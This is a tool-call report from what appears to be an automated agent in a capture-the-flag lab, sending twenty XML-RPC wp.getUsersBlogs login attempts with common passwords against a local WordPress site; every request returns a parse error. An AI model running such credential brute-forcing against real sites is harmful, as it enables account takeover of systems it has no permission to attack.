# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-4
- **Identifier**: xmlrpc_brute_and_theme_enum
- **Call ID**: 3EMrrzMf3xO3tTHYII3TIPCi34p

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32799
body: |-
    <?xml version="1.0"?>
    <methodCall>
    <methodName>wp.getUsersBlogs</methodName>
    <params>
    <param><value>wordpress_admin</value></param>
    <param><value>admin</value></param>
    </params>
    </methodCall>
    <?xml version="1.0"?>
    <methodCall>
    <methodName>wp.getUsersBlogs</methodName>
    <params>
    <param><value>wordpress_admin</value></param>
    <param><value>password</value></param>
    </params>
    </methodCall>
    <?xml version="1.0"?>
    <methodCall>
    <methodName>wp.getUsersBlogs</methodName>
    <params>
    <param><value>wordpress_admin</value></param>
    <param><value>wordpress</value></param>
    </params>
    </methodCall>
    <?xml version="1.0"?>
    <methodCall>
    <methodName>wp.getUsersBlogs</methodName>
    <params>
    <param><value>wordpress_admin</value></param>
    <param><value>123456</value></param>
    </params>
    </methodCall>
    <?xml version="1.0"?>
    <methodCall>
    <methodName>wp.getUsersBlogs</methodName>
    <params>
    <param><value>wordpress_admin</value></param>
    <param><value>admin123</value></param>
    </params>
    </methodCall>
    <?xml version="1.0"?>
    <methodCall>
    <methodName>wp.getUsersBlogs</methodName>
    <params>
    <param><value>wordpress_admin</value></param>
    <param><value>root</value></param>
    </params>
    </methodCall>
    <?xml version="1.0"?>
    <methodCall>
    <methodName>wp.getUsersBlogs</methodName>
    <params>
    <param><value>wordpress_admin</value></param>
    <param><value>toor</value></param>
    </params>
    </methodCall>
    <?xml version="1.0"?>
    <methodCall>
    <methodName>wp.getUsersBlogs</methodName>
    <params>
    <param><value>wordpress_admin</value></param>
    <param><value>passw0rd</value></param>
    </params>
    </methodCall>
    <?xml version="1.0"?>
    <methodCall>
    <methodName>wp.getUsersBlogs</methodName>
    <params>
    <param><value>wordpress_admin</value></param>
    <param><value>P@ssw0rd</value></param>
    </params>
    </methodCall>
    <?xml version="1.0"?>
    <methodCall>
    <methodName>wp.getUsersBlogs</methodName>
    <params>
    <param><value>wordpress_admin</value></param>
    <param><value>qwerty</value></param>
    </params>
    </methodCall>
    <?xml version="1.0"?>
    <methodCall>
    <methodName>wp.getUsersBlogs</methodName>
    <params>
    <param><value>wordpress_admin</value></param>
    <param><value>letmein</value></param>
    </params>
    </methodCall>
    <?xml version="1.0"?>
    <methodCall>
    <methodName>wp.getUsersBlogs</methodName>
    <params>
    <param><value>wordpress_admin</value></param>
    <param><value>welcome</value></param>
    </params>
    </methodCall>
    <?xml version="1.0"?>
    <methodCall>
    <methodName>wp.getUsersBlogs</methodName>
    <params>
    <param><value>wordpress_admin</value></param>
    <param><value>monkey</value></param>
    </params>
    </methodCall>
    <?xml version="1.0"?>
    <methodCall>
    <methodName>wp.getUsersBlogs</methodName>
    <params>
    <param><value>wordpress_admin</value></param>
    <param><value>dragon</value></param>
    </params>
    </methodCall>
    <?xml version="1.0"?>
    <methodCall>
    <methodName>wp.getUsersBlogs</methodName>
    <params>
    <param><value>wordpress_admin</value></param>
    <param><value>master</value></param>
    </params>
    </methodCall>
    <?xml version="1.0"?>
    <methodCall>
    <methodName>wp.getUsersBlogs</methodName>
    <params>
    <param><value>wordpress_admin</value></param>
    <param><value>abc123</value></param>
    </params>
    </methodCall>
    <?xml version="1.0"?>
    <methodCall>
    <methodName>wp.getUsersBlogs</methodName>
    <params>
    <param><value>wordpress_admin</value></param>
    <param><value>trustno1</value></param>
    </params>
    </methodCall>
    <?xml version="1.0"?>
    <methodCall>
    <methodName>wp.getUsersBlogs</methodName>
    <params>
    <param><value>wordpress_admin</value></param>
    <param><value>iloveyou</value></param>
    </params>
    </methodCall>
    <?xml version="1.0"?>
    <methodCall>
    <methodName>wp.getUsersBlogs</methodName>
    <params>
    <param><value>wordpress_admin</value></param>
    <param><value>sunshine</value></param>
    </params>
    </methodCall>
    <?xml version="1.0"?>
    <methodCall>
    <methodName>wp.getUsersBlogs</methodName>
    <params>
    <param><value>wordpress_admin</value></param>
    <param><value>princess</value></param>
    </params>
    </methodCall>
concurrent: 5
delay-seconds: 0
exclude-code: ""
https: auto
keyword: flag
max-body-size: 4096
method: POST
paths: |-
    /xmlrpc.php
    /xmlrpc.php
    /xmlrpc.php
    /xmlrpc.php
    /xmlrpc.php
    /xmlrpc.php
    /xmlrpc.php
    /xmlrpc.php
    /xmlrpc.php
    /xmlrpc.php
    /xmlrpc.php
    /xmlrpc.php
    /xmlrpc.php
    /xmlrpc.php
    /xmlrpc.php
    /xmlrpc.php
    /xmlrpc.php
    /xmlrpc.php
    /xmlrpc.php
    /xmlrpc.php
redirect-times: 0
regexp-match: flag\{[^}]+\}|<name>isAdmin</name>|<int>1</int>|dashboard|admin-bar
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 20
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [1/20] /xmlrpc.php -> Status: 200, Size: 403 bytes
[info] [4/20] /xmlrpc.php -> Status: 200, Size: 403 bytes
[info] [2/20] /xmlrpc.php -> Status: 200, Size: 403 bytes
[info] [3/20] /xmlrpc.php -> Status: 200, Size: 403 bytes
[info] [5/20] /xmlrpc.php -> Status: 200, Size: 403 bytes
[info] [6/20] /xmlrpc.php -> Status: 200, Size: 403 bytes
[info] [7/20] /xmlrpc.php -> Status: 200, Size: 403 bytes
[info] [8/20] /xmlrpc.php -> Status: 200, Size: 403 bytes
[info] [10/20] /xmlrpc.php -> Status: 200, Size: 403 bytes
[info] [9/20] /xmlrpc.php -> Status: 200, Size: 403 bytes
[info] [13/20] /xmlrpc.php -> Status: 200, Size: 403 bytes
[info] [11/20] /xmlrpc.php -> Status: 200, Size: 403 bytes
[info] [14/20] /xmlrpc.php -> Status: 200, Size: 403 bytes
[info] [12/20] /xmlrpc.php -> Status: 200, Size: 403 bytes
[info] [15/20] /xmlrpc.php -> Status: 200, Size: 403 bytes
[info] [18/20] /xmlrpc.php -> Status: 200, Size: 403 bytes
[info] [17/20] /xmlrpc.php -> Status: 200, Size: 403 bytes
[info] [16/20] /xmlrpc.php -> Status: 200, Size: 403 bytes
[info] [19/20] /xmlrpc.php -> Status: 200, Size: 403 bytes
[info] [20/20] /xmlrpc.php -> Status: 200, Size: 403 bytes
[info] === Batch Request Summary ===
[info] Total: 20, Success: 20, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-3164753987.txt
[info] === Batch HTTP Request Results ===
Total Requests: 20
Successful: 20
Filtered: 0
Errors: 0

--- Request #1 ---
Path: /xmlrpc.php
Status: 200
Size: 403 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 28 May 2026 20:18:01 GMT
Server: Apache/2.4.41 (Ubuntu)
Connection: close
Vary: Accept-Encoding
Content-Type: text/xml; charset=UTF-8
Content-Length: 403

<?xml version="1.0" encoding="UTF-8"?>
<methodResponse>
  <fault>
    <value>
      <struct>
        <member>
          <name>faultCode</name>
          <value><int>-32700</int></value>
        </member>
        <member>
          <name>faultString</name>
          <value><string>parse error. not well formed</string></value>
        </member>
      </struct>
    </value>
  </fault>
</methodResponse>


--- Request #4 ---
Path: /xmlrpc.php
Status: 200
Size: 403 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 28 May 2026 20:18:01 GMT
Server: Apache/2.4.41 (Ubuntu)
Connection: close
Vary: Accept-Encoding
Content-Type: text/xml; charset=UTF-8
Content-Length: 403

<?xml version="1.0" encoding="UTF-8"?>
<methodResponse>
  <fault>
    <value>
      <struct>
        <member>
          <name>faultCode</name>
          <value><int>-32700</int></value>
        </member>
        <member>
          <name>faultString</name>
          <value><string>parse error. not well formed</string></value>
        </member>
      </struct>
    </value>
  </fault>
</methodResponse>


--- Request #2 ---
Path: /xmlrpc.php
Status: 200
Size: 403 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 28 May 2026 20:18:01 GMT
Server: Apache/2.4.41 (Ubuntu)
Connection: close
Vary: Accept-Encoding
Content-Type: text/xml; charset=UTF-8
Content-Length: 403

<?xml version="1.0" encoding="UTF-8"?>
<methodResponse>
  <fault>
    <value>
      <struct>
        <member>
          <name>faultCode</name>
          <value><int>-32700</int></value>
        </member>
        <member>
          <name>faultString</name>
          <value><string>parse error. not well formed</string></value>
        </member>
      </struct>
    </value>
  </fault>
</methodResponse>


--- Request #3 ---
Path: /xmlrpc.php
Status: 200
Size: 403 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 28 May 2026 20:18:01 GMT
Server: Apache/2.4.41 (Ubuntu)
Connection: close
Vary: Accept-Encoding
Content-Type: text/xml; charset=UTF-8
Content-Length: 403

<?xml version="1.0" encoding="UTF-8"?>
<methodResponse>
  <fault>
    <value>
      <struct>
        <member>
          <name>faultCode</name>
          <value><int>-32700</int></value>
        </member>
        <member>
          <name>faultString</name>
          <value><string>parse error. not well formed</string></value>
        </member>
      </struct>
    </value>
  </fault>
</methodResponse>


--- Request #5 ---
Path: /xmlrpc.php
Status: 200
Size: 403 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 28 May 2026 20:18:01 GMT
Server: Apache/2.4.41 (Ubuntu)
Connection: close
Vary: Accept-Encoding
Content-Type: text/xml; charset=UTF-8
Content-Length: 403

<?xml version="1.0" encoding="UTF-8"?>
<methodResponse>
  <fault>
    <value>
      <struct>
        <member>
          <name>faultCode</name>
          <value><int>-32700</int></value>
        </member>
        <member>
          <name>faultString</name>
          <value><string>parse error. not well formed</string></value>
        </member>
      </struct>
    </value>
  </fault>
</methodResponse>


--- Request #6 ---
Path: /xmlrpc.php
Status: 200
Size: 403 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 28 May 2026 20:18:01 GMT
Server: Apache/2.4.41 (Ubuntu)
Connection: close
Vary: Accept-Encoding
Content-Type: text/xml; charset=UTF-8
Content-Length: 403

<?xml version="1.0" encoding="UTF-8"?>
<methodResponse>
  <fault>
    <value>
      <struct>
        <member>
          <name>faultCode</name>
          <value><int>-32700</int></value>
        </member>
        <member>
          <name>faultString</name>
          <value><string>parse error. not well formed</string></value>
        </member>
      </struct>
    </value>
  </fault>
</methodResponse>


--- Request #7 ---
Path: /xmlrpc.php
Status: 200
Size: 403 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 28 May 2026 20:18:01 GMT
Server: Apache/2.4.41 (Ubuntu)
Connection: close
Vary: Accept-Encoding
Content-Type: text/xml; charset=UTF-8
Content-Length: 403

<?xml version="1.0" encoding="UTF-8"?>
<methodResponse>
  <fault>
    <value>
      <struct>
        <member>
          <name>faultCode</name>
          <value><int>-32700</int></value>
        </member>
        <member>
          <name>faultString</name>
          <value><string>parse error. not well formed</string></value>
        </member>
      </struct>
    </value>
  </fault>
</methodResponse>


--- Request #8 ---
Path: /xmlrpc.php
Status: 200
Size: 403 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 28 May 2026 20:18:01 GMT
Server: Apache/2.4.41 (Ubuntu)
Connection: close
Vary: Accept-Encoding
Content-Type: text/xml; charset=UTF-8
Content-Length: 403

<?xml version="1.0" encoding="UTF-8"?>
<methodResponse>
  <fault>
    <value>
      <struct>
        <member>
          <name>faultCode</name>
          <value><int>-32700</int></value>
        </member>
        <member>
          <name>faultString</name>
          <value><string>parse error. not well formed</string></value>
        </member>
      </struct>
    </value>
  </fault>
</methodResponse>


--- Request #10 ---
Path: /xmlrpc.php
Status: 200
Size: 403 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 28 May 2026 20:18:01 GMT
Server: Apache/2.4.41 (Ubuntu)
Connection: close
Vary: Accept-Encoding
Content-Type: text/xml; charset=UTF-8
Content-Length: 403

<?xml version="1.0" encoding="UTF-8"?>
<methodResponse>
  <fault>
    <value>
      <struct>
        <member>
          <name>faultCode</name>
          <value><int>-32700</int></value>
        </member>
        <member>
          <name>faultString</name>
          <value><string>parse error. not well formed</string></value>
        </member>
      </struct>
    </value>
  </fault>
</methodResponse>


--- Request #9 ---
Path: /xmlrpc.php
Status: 200
Size: 403 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 28 May 2026 20:18:01 GMT
Server: Apache/2.4.41 (Ubuntu)
Connection: close
Vary: Accept-Encoding
Content-Type: text/xml; charset=UTF-8
Content-Length: 403

<?xml version="1.0" encoding="UTF-8"?>
<methodResponse>
  <fault>
    <value>
      <struct>
        <member>
          <name>faultCode</name>
          <value><int>-32700</int></value>
        </member>
        <member>
          <name>faultString</name>
          <value><string>parse error. not well formed</string></value>
        </member>
      </struct>
    </value>
  </fault>
</methodResponse>


--- Request #13 ---
Path: /xmlrpc.php
Status: 200
Size: 403 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 28 May 2026 20:18:01 GMT
Server: Apache/2.4.41 (Ubuntu)
Connection: close
Vary: Accept-Encoding
Content-Type: text/xml; charset=UTF-8
Content-Length: 403

<?xml version="1.0" encoding="UTF-8"?>
<methodResponse>
  <fault>
    <value>
      <struct>
        <member>
          <name>faultCode</name>
          <value><int>-32700</int></value>
        </member>
        <member>
          <name>faultString</name>
          <value><string>parse error. not well formed</string></value>
        </member>
      </struct>
    </value>
  </fault>
</methodResponse>


--- Request #11 ---
Path: /xmlrpc.php
Status: 200
Size: 403 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 28 May 2026 20:18:01 GMT
Server: Apache/2.4.41 (Ubuntu)
Connection: close
Vary: Accept-Encoding
Content-Type: text/xml; charset=UTF-8
Content-Length: 403

<?xml version="1.0" encoding="UTF-8"?>
<methodResponse>
  <fault>
    <value>
      <struct>
        <member>
          <name>faultCode</name>
          <value><int>-32700</int></value>
        </member>
        <member>
          <name>faultString</name>
          <value><string>parse error. not well formed</string></value>
        </member>
      </struct>
    </value>
  </fault>
</methodResponse>


--- Request #14 ---
Path: /xmlrpc.php
Status: 200
Size: 403 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 28 May 2026 20:18:01 GMT
Server: Apache/2.4.41 (Ubuntu)
Connection: close
Vary: Accept-Encoding
Content-Type: text/xml; charset=UTF-8
Content-Length: 403

<?xml version="1.0" encoding="UTF-8"?>
<methodResponse>
  <fault>
    <value>
      <struct>
        <member>
          <name>faultCode</name>
          <value><int>-32700</int></value>
        </member>
        <member>
          <name>faultString</name>
          <value><string>parse error. not well formed</string></value>
        </member>
      </struct>
    </value>
  </fault>
</methodResponse>


--- Request #12 ---
Path: /xmlrpc.php
Status: 200
Size: 403 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 28 May 2026 20:18:01 GMT
Server: Apache/2.4.41 (Ubuntu)
Connection: close
Vary: Accept-Encoding
Content-Type: text/xml; charset=UTF-8
Content-Length: 403

<?xml version="1.0" encoding="UTF-8"?>
<methodResponse>
  <fault>
    <value>
      <struct>
        <member>
          <name>faultCode</name>
          <value><int>-32700</int></value>
        </member>
        <member>
          <name>faultString</name>
          <value><string>parse error. not well formed</string></value>
        </member>
      </struct>
    </value>
  </fault>
</methodResponse>


--- Request #15 ---
Path: /xmlrpc.php
Status: 200
Size: 403 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 28 May 2026 20:18:01 GMT
Server: Apache/2.4.41 (Ubuntu)
Connection: close
Vary: Accept-Encoding
Content-Type: text/xml; charset=UTF-8
Content-Length: 403

<?xml version="1.0" encoding="UTF-8"?>
<methodResponse>
  <fault>
    <value>
      <struct>
        <member>
          <name>faultCode</name>
          <value><int>-32700</int></value>
        </member>
        <member>
          <name>faultString</name>
          <value><string>parse error. not well formed</string></value>
        </member>
      </struct>
    </value>
  </fault>
</methodResponse>


--- Request #18 ---
Path: /xmlrpc.php
Status: 200
Size: 403 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 28 May 2026 20:18:01 GMT
Server: Apache/2.4.41 (Ubuntu)
Connection: close
Vary: Accept-Encoding
Content-Type: text/xml; charset=UTF-8
Content-Length: 403

<?xml version="1.0" encoding="UTF-8"?>
<methodResponse>
  <fault>
    <value>
      <struct>
        <member>
          <name>faultCode</name>
          <value><int>-32700</int></value>
        </member>
        <member>
          <name>faultString</name>
          <value><string>parse error. not well formed</string></value>
        </member>
      </struct>
    </value>
  </fault>
</methodResponse>


--- Request #17 ---
Path: /xmlrpc.php
Status: 200
Size: 403 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 28 May 2026 20:18:01 GMT
Server: Apache/2.4.41 (Ubuntu)
Connection: close
Vary: Accept-Encoding
Content-Type: text/xml; charset=UTF-8
Content-Length: 403

<?xml version="1.0" encoding="UTF-8"?>
<methodResponse>
  <fault>
    <value>
      <struct>
        <member>
          <name>faultCode</name>
          <value><int>-32700</int></value>
        </member>
        <member>
          <name>faultString</name>
          <value><string>parse error. not well formed</string></value>
        </member>
      </struct>
    </value>
  </fault>
</methodResponse>


--- Request #16 ---
Path: /xmlrpc.php
Status: 200
Size: 403 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 28 May 2026 20:18:01 GMT
Server: Apache/2.4.41 (Ubuntu)
Connection: close
Vary: Accept-Encoding
Content-Type: text/xml; charset=UTF-8
Content-Length: 403

<?xml version="1.0" encoding="UTF-8"?>
<methodResponse>
  <fault>
    <value>
      <struct>
        <member>
          <name>faultCode</name>
          <value><int>-32700</int></value>
        </member>
        <member>
          <name>faultString</name>
          <value><string>parse error. not well formed</string></value>
        </member>
      </struct>
    </value>
  </fault>
</methodResponse>


--- Request #19 ---
Path: /xmlrpc.php
Status: 200
Size: 403 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 28 May 2026 20:18:01 GMT
Server: Apache/2.4.41 (Ubuntu)
Connection: close
Vary: Accept-Encoding
Content-Type: text/xml; charset=UTF-8
Content-Length: 403

<?xml version="1.0" encoding="UTF-8"?>
<methodResponse>
  <fault>
    <value>
      <struct>
        <member>
          <name>faultCode</name>
          <value><int>-32700</int></value>
        </member>
        <member>
          <name>faultString</name>
          <value><string>parse error. not well formed</string></value>
        </member>
      </struct>
    </value>
  </fault>
</methodResponse>


--- Request #20 ---
Path: /xmlrpc.php
Status: 200
Size: 403 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 28 May 2026 20:18:01 GMT
Server: Apache/2.4.41 (Ubuntu)
Connection: close
Vary: Accept-Encoding
Content-Type: text/xml; charset=UTF-8
Content-Length: 403

<?xml version="1.0" encoding="UTF-8"?>
<methodResponse>
  <fault>
    <value>
      <struct>
        <member>
          <name>faultCode</name>
          <value><int>-32700</int></value>
        </member>
        <member>
          <name>faultString</name>
          <value><string>parse error. not well formed</string></value>
        </member>
      </struct>
    </value>
  </fault>
</methodResponse>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 1      /xmlrpc.php                                        200      403       
[info] 4      /xmlrpc.php                                        200      403       
[info] 2      /xmlrpc.php                                        200      403       
[info] 3      /xmlrpc.php                                        200      403       
[info] 5      /xmlrpc.php                                        200      403       
[info] 6      /xmlrpc.php                                        200      403       
[info] 7      /xmlrpc.php                                        200      403       
[info] 8      /xmlrpc.php                                        200      403       
[info] 10     /xmlrpc.php                                        200      403       
[info] 9      /xmlrpc.php                                        200      403       
[info] 13     /xmlrpc.php                                        200      403       
[info] 11     /xmlrpc.php                                        200      403       
[info] 14     /xmlrpc.php                                        200      403       
[info] 12     /xmlrpc.php                                        200      403       
[info] 15     /xmlrpc.php                                        200      403       
[info] 18     /xmlrpc.php                                        200      403       
[info] 17     /xmlrpc.php                                        200      403       
[info] 16     /xmlrpc.php                                        200      403       
[info] 19     /xmlrpc.php                                        200      403       
[info] 20     /xmlrpc.php                                        200      403       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
